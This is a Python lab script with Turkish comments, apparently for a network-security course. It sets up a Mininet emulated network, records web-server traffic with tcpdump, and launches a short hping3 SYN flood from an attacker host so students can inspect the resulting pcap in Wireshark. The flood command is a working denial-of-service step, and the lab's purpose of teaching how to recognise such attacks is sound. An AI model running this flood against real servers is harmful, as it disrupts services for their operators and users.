#!/usr/bin/env python3
"""Kisi 2 - SYN flood'u Wireshark icin kaydet.

Agi kurar, web sunucusuna gelen trafigi arka planda kaydederken kisa bir
SYN flood yapar. Sonucta syn_saldiri.pcap dosyasini Wireshark ile acabilirsiniz.

Kullanim: sudo python3 wireshark_yakala.py
"""
import os
import signal
import sys
import time

from mininet.clean import cleanup

from ag import agi_kur, agi_kapat, SUNUCULAR

WEB = SUNUCULAR["web"]
PCAP = "syn_saldiri.pcap"
BURADA = os.path.dirname(os.path.abspath(__file__))


def main():
    if os.geteuid():
        sys.exit("Basina sudo yaz: sudo python3 wireshark_yakala.py")
    cleanup()
    print("Ag kuruluyor (10-20 sn)...", flush=True)
    net = agi_kur(kullanici=3, gecikme=False)
    try:
        a1 = net["a1"]
        web = net["web"]
        k1 = net["k1"]
        intf = str(web.defaultIntf())

        # Isinma: ARP tablolari dolsun (yoksa ilk paketler dusebilir)
        a1.cmd("ping -c1 -W2 %s >/dev/null 2>&1" % WEB)
        k1.cmd("ping -c1 -W2 %s >/dev/null 2>&1" % WEB)

        web.cmd("rm -f /tmp/%s" % PCAP)
        print("Kayit basladi, saldiri geliyor...", flush=True)

        # Kaydi ARKA PLANDA baslat (saldiri boyunca calissin), tam yol ile
        cap = web.popen(
            "/usr/bin/tcpdump -ni %s -w /tmp/%s -c 5000 'tcp and port 80'"
            % (intf, PCAP), shell=True)
        time.sleep(1)

        # Once mesru bir kullanici ziyareti (pcap'te normal trafik de olsun)
        k1.cmd("curl -s -o /dev/null --max-time 3 http://%s/ >/dev/null 2>&1" % WEB)

        # SYN flood (tam yol ile)
        f1 = a1.popen("/usr/sbin/hping3 -S -p 80 --flood %s" % WEB, shell=True)
        time.sleep(4)
        a1.cmd("pkill -9 -f hping3")
        try:
            f1.kill()
        except Exception:
            pass

        # Kaydi duzgun kapat (flush icin)
        time.sleep(1)
        try:
            cap.send_signal(signal.SIGINT)
        except Exception:
            pass
        web.cmd("pkill -INT -f tcpdump")
        time.sleep(2)
        try:
            cap.kill()
        except Exception:
            pass

        hedef = os.path.join(BURADA, PCAP)
        os.system("cp /tmp/%s '%s' 2>/dev/null" % (PCAP, hedef))
        os.system("chmod 666 '%s' 2>/dev/null" % hedef)

        sayi = web.cmd("tcpdump -r /tmp/%s 2>/dev/null | wc -l" % PCAP).strip()
        print("\nKaydedilen paket sayisi:", sayi, flush=True)
        print("Dosya:", hedef, flush=True)
        print("Bu dosyayi Wireshark ile acabilirsiniz.", flush=True)
    finally:
        agi_kapat(net)


if __name__ == "__main__":
    main()
